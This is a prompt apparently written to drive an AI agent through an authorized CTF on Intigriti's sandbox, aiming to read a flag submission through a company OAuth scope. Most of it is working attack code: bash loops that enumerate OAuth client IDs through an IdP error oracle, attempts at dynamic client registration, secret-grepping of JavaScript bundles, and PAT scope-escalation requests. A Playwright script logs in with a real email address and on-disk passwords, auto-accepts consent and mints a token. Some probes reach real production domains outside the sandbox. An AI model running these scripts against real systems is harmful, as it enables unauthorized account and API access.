# Pass 42 — The Client ID Hunt

Copy this entire prompt into the VM Claude session. Self-contained.

---

## CONTEXT

Authorized CTF on `app.pwn.intigriti.rocks`. Goal: read `pocDescription`
from submission `FLAGPROJECT-MSH5B19R`.

**The gap is exactly one string: an OAuth client_id.**

Pass 41 proved:
- Target: `GET https://api.pwn.intigriti.rocks/external/company/v2.1/submissions/FLAGPROJECT-MSH5B19R`
- Needs: Bearer token with `company_external_api` scope
- `bff-init` (only known client) is confidential + CANNOT request `company_external_api` scope
- Company Swagger UI has `usePkceWithAuthorizationCodeGrant: true` → a PUBLIC client exists
- Swagger UI placeholder: `clientId: "enter-your-client-id"` → the ID wasn't filled in
- IdP oracle: valid client+scope → `/Account/Login`, invalid → `/Error?errorId=...`
- IdP has 34 scopes including `company_external_api`
- IdP token endpoint: check `/.well-known/openid-configuration`

**Account**: ogunlanadayo01187@gmail.com (creds on disk at `/home/ubuntu/intigriti-pwn-creds/`)

**Rules**: `X-Intigriti-Username: treyky`, 2.5s pacing.
Flag → `/tmp/flag.txt` ONLY. Results → `vm-results/42-client-id-results.md`.

---

## PHASE 1: Research the Real Intigriti API (Highest Signal)

The sandbox mirrors the real Intigriti platform. Their public API docs
will list the OAuth client_id for external API consumers.

```bash
# Fetch Intigriti's real API documentation pages
# These are PUBLIC docs, within scope to read

URLS=(
  "https://docs.intigriti.com"
  "https://docs.intigriti.com/reference"
  "https://docs.intigriti.com/reference/authentication"
  "https://docs.intigriti.com/reference/oauth"
  "https://docs.intigriti.com/reference/authorization"
  "https://docs.intigriti.com/reference/getting-started"
  "https://docs.intigriti.com/docs/authentication"
  "https://docs.intigriti.com/docs/oauth"
  "https://docs.intigriti.com/reference/api-authentication"
  "https://developer.intigriti.com"
  "https://api.intigriti.com/docs"
  "https://api.intigriti.com/swagger"
  "https://kb.intigriti.com/en/articles/external-api"
  "https://kb.intigriti.com/en/articles/api"
  "https://app.intigriti.com/external/company/swagger"
  "https://app.intigriti.com/external/researcher/swagger"
)

for URL in "${URLS[@]}"; do
  echo -e "\n=== $URL ==="
  BODY=$(curl -sS -L --max-time 15 "$URL" 2>&1)
  CODE=$?
  
  # Check for client_id mentions
  if echo "$BODY" | grep -qi "client.id\|client_id\|clientId\|oauth.*client"; then
    echo "*** CLIENT_ID REFERENCE FOUND ***"
    echo "$BODY" | grep -i "client.id\|client_id\|clientId" | head -20
  fi
  
  # Check for any useful auth info
  if echo "$BODY" | grep -qi "scope\|bearer\|authorization.*code\|pkce"; then
    echo "[Auth info found]"
    echo "$BODY" | grep -i "scope\|bearer\|authorization.*code\|pkce\|company_external" | head -10
  fi
  
  echo "Length: ${#BODY}"
  sleep 2
done
```

**ALSO**: Search the web directly for Intigriti API client_id:

```bash
# Web search via curl to find public references to Intigriti's OAuth client_id
# Check GitHub, blog posts, integration guides

SEARCH_URLS=(
  "https://github.com/search?q=intigriti+client_id&type=code"
  "https://github.com/search?q=intigriti+oauth+clientId&type=code"
  "https://github.com/search?q=%22company_external_api%22+intigriti&type=code"
)

# Also check Intigriti's own GitHub repos for config
REPO_URLS=(
  "https://raw.githubusercontent.com/intigriti/api-examples/main"
  "https://raw.githubusercontent.com/intigriti/external-api/main"
)

for URL in "${SEARCH_URLS[@]}" "${REPO_URLS[@]}"; do
  echo -e "\n=== $URL ==="
  curl -sS -L --max-time 15 "$URL" 2>&1 | head -100
  sleep 2
done
```

**CRITICAL**: If ANY page mentions a client_id, RECORD IT IMMEDIATELY and
skip to Phase 5 (token mint).

---

## PHASE 2: IdP Client ID Oracle Enumeration

The IdP tells us instantly if a client_id is valid. Brute-force common names.

```bash
#!/bin/bash
IDP="https://login.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"
SCOPE="company_external_api"

# Get the authorize endpoint
AUTH_EP=$(curl -sS -H "$HDR" "$IDP/.well-known/openid-configuration" \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['authorization_endpoint'])")
echo "Authorize endpoint: $AUTH_EP"

TOKEN_EP=$(curl -sS -H "$HDR" "$IDP/.well-known/openid-configuration" \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['token_endpoint'])")
echo "Token endpoint: $TOKEN_EP"
sleep 2

# Save these for Phase 5
echo "$AUTH_EP" > /tmp/auth_ep.txt
echo "$TOKEN_EP" > /tmp/token_ep.txt

# Oracle function: returns "VALID" or "INVALID"
check_client() {
  local CID="$1"
  local RESP=$(curl -sS -D- -o /dev/null -w "%{redirect_url}" \
    -H "$HDR" \
    "$AUTH_EP?client_id=$CID&response_type=code&scope=openid+$SCOPE&redirect_uri=https://api.pwn.intigriti.rocks/external/company/swagger/oauth2-redirect.html&code_challenge=test&code_challenge_method=S256" \
    2>&1)
  
  if echo "$RESP" | grep -q "Account/Login\|login"; then
    echo "VALID  : $CID"
    echo "$CID" >> /tmp/valid_clients.txt
  elif echo "$RESP" | grep -q "Error\|error"; then
    echo "invalid: $CID"
  else
    echo "UNKNOWN: $CID → $RESP"
    echo "$CID UNKNOWN $RESP" >> /tmp/valid_clients.txt
  fi
}

> /tmp/valid_clients.txt

# ===== TIER 1: Most likely names (Intigriti naming conventions) =====
echo -e "\n=== TIER 1: Platform-style names ==="
TIER1=(
  "company" "company-api" "company-external" "company-external-api"
  "external-api" "external" "external-company"
  "api" "api-client" "public-api" "public"
  "swagger" "swagger-ui" "swagger-client"
  "intigriti" "intigriti-api" "intigriti-company"
  "intigriti-external" "intigriti-external-api"
  "intigriti-company-api" "intigriti-company-external"
  "partner" "partner-api" "integration" "integration-api"
  "bff-company" "bff-external" "company-portal"
  "company-init" "company-bff" "external-init"
)

for CID in "${TIER1[@]}"; do
  check_client "$CID"
  sleep 2.5
done

# ===== TIER 2: Real Intigriti patterns =====
echo -e "\n=== TIER 2: Real Intigriti patterns ==="
TIER2=(
  "company_external_api" "researcher_external_api"
  "CompanyExternalApi" "ResearcherExternalApi"
  "company.external.api" "researcher.external.api"
  "company-web" "researcher-web" "triage-web"
  "company-spa" "triage-spa" "support-spa"
  "bff-company" "bff-triage" "bff-support"
  "pwn" "pwn-api" "pwn-company" "pwn-external"
  "ctf" "ctf-api" "flag" "capture-our-flag"
)

for CID in "${TIER2[@]}"; do
  check_client "$CID"
  sleep 2.5
done

# ===== TIER 3: Common OAuth client_id conventions =====
echo -e "\n=== TIER 3: Common conventions ==="
TIER3=(
  "default" "web" "app" "portal" "dashboard"
  "admin" "admin-api" "internal" "internal-api"
  "mobile" "ios" "android"
  "test" "dev" "development" "staging" "sandbox"
  "demo" "example" "sample"
  "client" "client1" "my-client" "my-app"
  "spa" "frontend" "backend" "service"
  "token-exchange" "impersonation"
)

for CID in "${TIER3[@]}"; do
  check_client "$CID"
  sleep 2.5
done

echo -e "\n=== RESULTS ==="
echo "Valid/unknown clients found:"
cat /tmp/valid_clients.txt
```

**IF A VALID CLIENT IS FOUND**: Skip immediately to Phase 5.

---

## PHASE 3: Dynamic Client Registration (DCR)

If the IdP supports RFC 7591, we can REGISTER our own public client.

```bash
IDP="https://login.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

# Check registration endpoint from OIDC config
REG_EP=$(curl -sS -H "$HDR" "$IDP/.well-known/openid-configuration" \
  | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('registration_endpoint','NOT_FOUND'))")
echo "Registration endpoint: $REG_EP"
sleep 2

# Try standard DCR endpoints even if not advertised
DCR_ENDPOINTS=(
  "$IDP/connect/register"
  "$IDP/api/clients"
  "$IDP/clients"
  "$IDP/register"
  "$IDP/.well-known/openid-registration"
)

for EP in "${DCR_ENDPOINTS[@]}"; do
  echo -e "\n=== POST $EP ==="
  curl -sS -D- -X POST \
    -H "$HDR" \
    -H "Content-Type: application/json" \
    -d '{
      "client_name": "company-external-test",
      "grant_types": ["authorization_code"],
      "response_types": ["code"],
      "redirect_uris": ["https://api.pwn.intigriti.rocks/external/company/swagger/oauth2-redirect.html"],
      "token_endpoint_auth_method": "none",
      "scope": "openid company_external_api"
    }' \
    "$EP" 2>&1 | head -30
  sleep 2.5
done

# Also try with Bearer auth (our PAT)
PAT=$(cat /home/ubuntu/intigriti-pwn-creds/main.pat 2>/dev/null || echo "")
if [ -n "$PAT" ]; then
  echo -e "\n=== DCR with PAT auth ==="
  curl -sS -D- -X POST \
    -H "$HDR" \
    -H "Authorization: Bearer $PAT" \
    -H "Content-Type: application/json" \
    -d '{
      "client_name": "company-access",
      "grant_types": ["authorization_code"],
      "response_types": ["code"],
      "redirect_uris": ["https://api.pwn.intigriti.rocks/external/company/swagger/oauth2-redirect.html"],
      "token_endpoint_auth_method": "none",
      "scope": "openid company_external_api"
    }' \
    "$IDP/connect/register" 2>&1 | head -30
fi
```

---

## PHASE 4: Deep Source Analysis + Secret Hunting

Grep the SPA bundle and every accessible config for client_id or client_secret.

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"
COOKIE=$(cat /home/ubuntu/intigriti-pwn-creds/main.cookies)
CSRF=$(cat /home/ubuntu/intigriti-pwn-creds/main.csrf)

# 4A: Download fresh SPA bundle
echo "=== Downloading SPA bundle ==="
curl -sS -H "$HDR" \
  -H "Cookie: __Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF" \
  "$BASE/researcher/main.js" -o /tmp/main.js
echo "Size: $(wc -c < /tmp/main.js)"
sleep 3

# 4B: Deep grep for ANY client/secret/oauth references
echo -e "\n=== Client ID patterns ==="
grep -oiE '(client[_-]?id|clientId)["\x27:\s=]+["\x27]?[a-zA-Z0-9_.-]{3,80}' /tmp/main.js | head -30

echo -e "\n=== Client secret patterns ==="
grep -oiE '(client[_-]?secret|clientSecret)["\x27:\s=]+["\x27]?[a-zA-Z0-9_./+=-]{3,100}' /tmp/main.js | head -20

echo -e "\n=== OAuth/OIDC config blocks ==="
grep -oiE '(oauth|oidc|openid|authorize|token_endpoint|auth_endpoint)["\x27:\s=]+["\x27]?https?://[^\s"\x27]{5,200}' /tmp/main.js | head -20

echo -e "\n=== GUID patterns (potential client_ids) ==="
grep -oE '[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}' /tmp/main.js | sort -u | head -20

echo -e "\n=== All 'client' occurrences in context ==="
grep -oP '.{0,60}client.{0,60}' /tmp/main.js | head -40

echo -e "\n=== All 'scope' occurrences in context ==="
grep -oP '.{0,40}scope.{0,40}' /tmp/main.js | head -40

echo -e "\n=== All 'company' occurrences in context ==="
grep -oP '.{0,40}company.{0,40}' /tmp/main.js | head -40

echo -e "\n=== All 'external' occurrences in context ==="
grep -oP '.{0,40}external.{0,40}' /tmp/main.js | head -40
sleep 3

# 4C: Check for source maps (try variations)
echo -e "\n=== Source maps ==="
for MAP in "main.js.map" "main.js.map.gz" "runtime.js.map" "polyfills.js.map" \
           "vendor.js.map" "scripts.js.map" "styles.css.map"; do
  CODE=$(curl -sS -o /dev/null -w "%{http_code}" -H "$HDR" "$BASE/researcher/$MAP")
  echo "  $MAP → $CODE"
  if [ "$CODE" = "200" ]; then
    echo "  *** SOURCE MAP EXISTS! Downloading... ***"
    curl -sS -H "$HDR" "$BASE/researcher/$MAP" -o "/tmp/$MAP"
    echo "  Size: $(wc -c < /tmp/$MAP)"
  fi
  sleep 1
done

# 4D: Check env.json for all portals (even non-existent ones may have config)
echo -e "\n=== Portal env.json with client hints ==="
for PORTAL in researcher company triage support admin; do
  BODY=$(curl -sS -H "$HDR" \
    -H "Cookie: __Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF" \
    "$BASE/$PORTAL/assets/config/env.json" 2>&1)
  if echo "$BODY" | python3 -m json.tool >/dev/null 2>&1; then
    echo "  $PORTAL/env.json → valid JSON:"
    echo "$BODY" | python3 -m json.tool
    # Check for client_id in the JSON
    if echo "$BODY" | grep -qi "client"; then
      echo "  *** CLIENT REFERENCE! ***"
    fi
  fi
  sleep 2.5
done

# 4E: Check the Swagger UIs for more config
echo -e "\n=== Company Swagger UI full HTML ==="
curl -sS -H "$HDR" "https://api.pwn.intigriti.rocks/external/company/swagger" \
  -o /tmp/company-swagger.html
echo "Size: $(wc -c < /tmp/company-swagger.html)"

# Extract ALL JavaScript config from Swagger UI
echo -e "\nAll configObject / initOAuth references:"
grep -oP '(configObject|initOAuth|oauth2RedirectUrl|clientId|clientSecret|appName|scopeSeparator|additionalQueryStringParams)\s*[:=]\s*.{0,200}' /tmp/company-swagger.html | head -30

# Check if there's a separate swagger config JSON
echo -e "\n=== Swagger config endpoints ==="
for P in "swagger-resources" "swagger/config" "swagger-config" \
         "swagger/v2.1/swagger.json" "swagger/v2.0/swagger.json" \
         "openapi.json" "api-docs"; do
  CODE=$(curl -sS -o /tmp/swag-cfg.txt -w "%{http_code}" \
    -H "$HDR" "https://api.pwn.intigriti.rocks/external/company/$P")
  if [ "$CODE" != "404" ]; then
    echo "  [$CODE] /external/company/$P"
    head -c 500 /tmp/swag-cfg.txt
    echo
  fi
  sleep 2
done
sleep 3

# 4F: Check the RESEARCHER Swagger for OAuth config too
echo -e "\n=== Researcher Swagger initOAuth ==="
curl -sS -H "$HDR" "https://api.pwn.intigriti.rocks/external/researcher/swagger" \
  | grep -oP '(initOAuth|clientId|oauth).{0,200}' | head -10

# 4G: Check the IdP itself for client enumeration
echo -e "\n=== IdP admin/discovery endpoints ==="
IDP="https://login.pwn.intigriti.rocks"
for P in "/.well-known/openid-configuration" "/api/clients" "/clients" \
         "/admin" "/diagnostics" "/.well-known/openid-configuration/jwks" \
         "/connect/authorize/callback" "/Account/Register" \
         "/Account/Register?returnUrl=" "/Identity/Account/Register"; do
  BODY=$(curl -sS -D- -o /tmp/idp-enum.txt -w "\n%{http_code}" \
    -H "$HDR" "$IDP$P" 2>&1)
  CODE=$(echo "$BODY" | tail -1)
  if [ "$CODE" != "404" ] && [ "$CODE" != "000" ]; then
    BLEN=$(wc -c < /tmp/idp-enum.txt)
    echo "  [$CODE] $P (${BLEN}B)"
    if [ "$BLEN" -lt 5000 ]; then
      cat /tmp/idp-enum.txt | head -20
    fi
  fi
  sleep 2
done
```

---

## PHASE 5: MINT THE TOKEN (Execute When Client ID Found)

The moment you find a valid client_id, execute this PKCE auth-code flow:

```python
#!/usr/bin/env python3 -I
"""
PKCE OAuth flow to get company_external_api token.
Replace CLIENT_ID with the discovered value.
"""
import hashlib, base64, secrets, json, time, os, sys
import subprocess

CLIENT_ID = "REPLACE_WITH_DISCOVERED_CLIENT_ID"  # ← FILL THIS IN
SCOPE = "openid company_external_api"
REDIRECT_URI = "https://api.pwn.intigriti.rocks/external/company/swagger/oauth2-redirect.html"
TARGET = "FLAGPROJECT-MSH5B19R"

AUTH_EP = open("/tmp/auth_ep.txt").read().strip()
TOKEN_EP = open("/tmp/token_ep.txt").read().strip()

# Generate PKCE
code_verifier = secrets.token_urlsafe(64)[:128]
code_challenge = base64.urlsafe_b64encode(
    hashlib.sha256(code_verifier.encode()).digest()
).rstrip(b'=').decode()

state = secrets.token_urlsafe(32)

print(f"Client: {CLIENT_ID}")
print(f"Verifier: {code_verifier}")
print(f"Challenge: {code_challenge}")
print(f"State: {state}")

# Step 1: Build authorize URL
from urllib.parse import urlencode, urlparse, parse_qs
auth_params = urlencode({
    "client_id": CLIENT_ID,
    "response_type": "code",
    "scope": SCOPE,
    "redirect_uri": REDIRECT_URI,
    "code_challenge": code_challenge,
    "code_challenge_method": "S256",
    "state": state,
})
auth_url = f"{AUTH_EP}?{auth_params}"
print(f"\nAuthorize URL:\n{auth_url}")

# Step 2: Use Playwright to complete the flow (we have an active IdP session)
from playwright.sync_api import sync_playwright

with sync_playwright() as p:
    browser = p.chromium.launch(headless=True)
    ctx = browser.new_context(extra_http_headers={"X-Intigriti-Username": "treyky"})
    page = ctx.new_page()

    # First, establish IdP session by logging in
    print("\nLogging into IdP...")
    page.goto("https://app.pwn.intigriti.rocks/auth/dashboard", wait_until="networkidle", timeout=60000)
    time.sleep(3)

    if "login.pwn" in page.url:
        # Email step
        email_el = page.locator('input[name="Input.Email"], input[type="email"]')
        if email_el.count() > 0:
            email_el.first.fill("ogunlanadayo01187@gmail.com")
            page.locator('button[name="button"][value="login"]').first.click()
            page.wait_for_load_state("networkidle", timeout=15000)
            time.sleep(2)

        # Password step
        pw = ""
        for path in ["/home/ubuntu/intigriti-pwn-creds/main.password",
                     "/home/ubuntu/intigriti-pwn-creds/password.txt",
                     "/home/ubuntu/.intigriti_password", "/tmp/.pw"]:
            try: pw = open(path).read().strip(); break
            except: pass
        if not pw:
            pw = os.environ.get("INTIGRITI_PASSWORD", "")

        if pw:
            pw_el = page.locator('input[type="password"]')
            if pw_el.count() > 0:
                pw_el.first.fill(pw)
                page.locator('button[name="button"][value="login"]').first.click()
                page.wait_for_load_state("networkidle", timeout=30000)
                time.sleep(3)

    print(f"Post-login URL: {page.url}")

    # Now navigate to the authorize URL — IdP should recognize our session
    # and redirect back with an auth code
    captured_url = [None]

    def on_response(response):
        url = response.url
        if "oauth2-redirect" in url or "code=" in url:
            captured_url[0] = url
            print(f"CAPTURED REDIRECT: {url}")

    page.on("response", on_response)

    print(f"\nNavigating to authorize...")
    try:
        page.goto(auth_url, wait_until="networkidle", timeout=30000)
    except Exception as e:
        print(f"Navigation: {e}")

    final_url = page.url
    print(f"Final URL: {final_url}")

    # Check if we got a consent screen
    if "consent" in page.content().lower() or "allow" in page.content().lower():
        print("CONSENT SCREEN! Clicking allow...")
        page.locator('button:has-text("Yes"), button:has-text("Allow"), button:has-text("Accept"), input[type="submit"]').first.click()
        page.wait_for_load_state("networkidle", timeout=15000)
        final_url = page.url
        print(f"Post-consent URL: {final_url}")

    # Extract auth code from redirect
    code = None
    check_urls = [final_url]
    if captured_url[0]:
        check_urls.append(captured_url[0])

    for url in check_urls:
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        if "code" in params:
            code = params["code"][0]
            break
        # Also check fragment
        if parsed.fragment:
            frag_params = parse_qs(parsed.fragment)
            if "code" in frag_params:
                code = frag_params["code"][0]
                break

    if not code:
        print(f"\nNO AUTH CODE CAPTURED!")
        print(f"Page content preview: {page.content()[:2000]}")
        # Try extracting from the page URL bar
        print(f"All captured URLs: {check_urls}")
        browser.close()
        sys.exit(1)

    print(f"\nAUTH CODE: {code}")
    browser.close()

# Step 3: Exchange code for token
print(f"\nExchanging code for token...")
import urllib.request, urllib.parse

token_data = urllib.parse.urlencode({
    "grant_type": "authorization_code",
    "client_id": CLIENT_ID,
    "code": code,
    "redirect_uri": REDIRECT_URI,
    "code_verifier": code_verifier,
}).encode()

req = urllib.request.Request(TOKEN_EP, data=token_data,
    headers={"Content-Type": "application/x-www-form-urlencoded",
             "X-Intigriti-Username": "treyky"})

try:
    resp = urllib.request.urlopen(req, timeout=15)
    token_json = json.loads(resp.read())
    print(f"\nTOKEN RESPONSE:")
    print(json.dumps(token_json, indent=2))

    access_token = token_json.get("access_token", "")
    print(f"\nAccess token: {access_token[:100]}...")

    # Step 4: USE THE TOKEN TO GET THE FLAG
    print(f"\n=== FETCHING SUBMISSION ===")
    sub_url = f"https://api.pwn.intigriti.rocks/external/company/v2.1/submissions/{TARGET}"
    req2 = urllib.request.Request(sub_url, headers={
        "Authorization": f"Bearer {access_token}",
        "X-Intigriti-Username": "treyky",
        "Accept": "application/json",
    })
    resp2 = urllib.request.urlopen(req2, timeout=15)
    sub_data = resp2.read().decode()
    print(f"Status: {resp2.status}")

    sub_json = json.loads(sub_data)
    poc = sub_json.get("pocDescription", sub_json.get("poc_description", ""))

    if poc:
        print(f"\n!!! FLAG FOUND !!!")
        with open("/tmp/flag.txt", "w") as f:
            f.write(poc)
        print("Written to /tmp/flag.txt")
    else:
        print(f"\nSubmission data (no pocDescription found):")
        print(json.dumps(sub_json, indent=2)[:5000])
        # Save full response for analysis
        with open("/tmp/submission_full.json", "w") as f:
            json.dump(sub_json, f, indent=2)

except urllib.error.HTTPError as e:
    body = e.read().decode()
    print(f"HTTP {e.code}: {body[:1000]}")
except Exception as e:
    print(f"Error: {e}")
```

---

## PHASE 6: Company Account Registration (Parallel Track)

If Phases 1-4 fail, try registering a company account on the IdP directly.

```bash
IDP="https://login.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

# Check if registration page exists
echo "=== Registration endpoints ==="
for P in "/Account/Register" "/Identity/Account/Register" "/register" \
         "/signup" "/Account/Signup" "/Account/Create"; do
  RESP=$(curl -sS -D- -o /tmp/reg.html -w "\n%{http_code}" \
    -H "$HDR" "$IDP$P" 2>&1)
  CODE=$(echo "$RESP" | tail -1)
  if [ "$CODE" != "404" ]; then
    echo "  [$CODE] $P ($(wc -c < /tmp/reg.html)B)"
    # Check for form fields
    grep -oP '<input[^>]*(name|id)="[^"]*"[^>]*>' /tmp/reg.html | head -10
    grep -oP '<select[^>]*(name|id)="[^"]*"[^>]*>' /tmp/reg.html | head -5
  fi
  sleep 2
done

# Check if the BFF has a company registration path
echo -e "\n=== BFF registration paths ==="
BASE="https://app.pwn.intigriti.rocks"
for P in "/auth/register" "/auth/register/company" "/register" \
         "/register/company" "/signup" "/signup/company" \
         "/auth/signup" "/auth/signup/company" \
         "/company/register" "/company/signup"; do
  CODE=$(curl -sS -o /dev/null -w "%{http_code}" \
    -H "$HDR" -H "Cookie: __Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF" \
    "$BASE$P" 2>&1)
  if [ "$CODE" != "404" ]; then
    echo "  [$CODE] $P"
  fi
  sleep 2
done
```

---

## PHASE 7: PAT Scope Escalation

Check if our researcher account can generate a PAT with broader scopes.

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"
COOKIE=$(cat /home/ubuntu/intigriti-pwn-creds/main.cookies)
CSRF=$(cat /home/ubuntu/intigriti-pwn-creds/main.csrf)

# Check PAT management endpoints
echo "=== PAT endpoints ==="
for P in "/api/core/researcher/personal-access-tokens" \
         "/api/core/researcher/pat" \
         "/api/core/researcher/api-tokens" \
         "/api/core/researcher/settings/tokens" \
         "/api/core/researcher/account/tokens"; do
  RESP=$(curl -sS -D- \
    -H "$HDR" \
    -H "X-CSRF-TOKEN: $CSRF" \
    -H "Cookie: __Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF" \
    -H "Accept: application/json" \
    "$BASE$P" 2>&1)
  echo "  $P"
  echo "$RESP" | head -5
  echo "---"
  sleep 2.5
done

# Try creating a PAT with company scope
echo -e "\n=== Create PAT with company scope ==="
for P in "/api/core/researcher/personal-access-tokens" \
         "/api/core/researcher/pat"; do
  curl -sS -D- -X POST \
    -H "$HDR" \
    -H "X-CSRF-TOKEN: $CSRF" \
    -H "Cookie: __Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF" \
    -H "Content-Type: application/json" \
    -d '{"name":"test","scopes":["company_external_api"],"expiresAt":"2027-01-01"}' \
    "$BASE$P" 2>&1 | head -20
  sleep 2.5
done
```

---

## PHASE 8: Exhaustive Client ID Patterns (If Still Not Found)

If nothing worked yet, go wider. Try GUIDs, numbered patterns, etc.

```bash
# Check if the company Swagger spec itself names a client
echo "=== Extract OAuth config from company OpenAPI spec ==="
curl -sS -H "$HDR" \
  "https://api.pwn.intigriti.rocks/external/company/swagger/v2.1/swagger.json" \
  | python3 -c "
import sys, json
spec = json.load(sys.stdin)
# Print ALL security-related config
for key in ['securityDefinitions', 'components']:
    if key in spec:
        sec = spec[key]
        if 'securitySchemes' in sec:
            print(json.dumps(sec['securitySchemes'], indent=2))
        elif 'security' in str(sec).lower():
            print(json.dumps(sec, indent=2))
# Print info block (may have x-client-id extension)
if 'info' in spec:
    print(json.dumps(spec['info'], indent=2))
# Print any x- extensions at root
for k, v in spec.items():
    if k.startswith('x-'):
        print(f'{k}: {json.dumps(v)}')
" 2>&1
sleep 3

# More client_id patterns
echo -e "\n=== Extended client_id enumeration ==="
EXTENDED=(
  # Duende IdentityServer defaults and conventions
  "interactive" "interactive.public" "interactive.confidential"
  "web" "web.public" "native" "m2m" "machine"
  "spa" "angular" "react" "js_oidc"
  "postman" "insomnia" "httpie" "curl"
  # Intigriti-specific with variations
  "intigriti.company" "intigriti.researcher" "intigriti.external"
  "ext-company" "ext-researcher" "ext-api"
  "company_api" "researcher_api" "triage_api"
  "company-client" "researcher-client"
  # With environment prefix
  "pwn-company" "pwn-external" "pwn-api"
  "dev-company" "staging-company" "test-company"
  # Numbered
  "client1" "client2" "client-1" "client-2"
  # From the app
  "bff" "bff-public" "bff-spa"
  # Kebab variations of scope name
  "company-external-api" "researcher-external-api"
)

for CID in "${EXTENDED[@]}"; do
  check_client "$CID"
  sleep 2.5
done
```

---

## RECORDING

Write ALL results to `vm-results/42-client-id-results.md`.

**The instant you find a valid client_id that accepts `company_external_api` scope, 
execute Phase 5 immediately. That's the entire game.**

If Phase 5 gets the submission but `pocDescription` is empty or encrypted,
record the FULL response — the flag might be in another field.

**Flag → `/tmp/flag.txt` ONLY.**
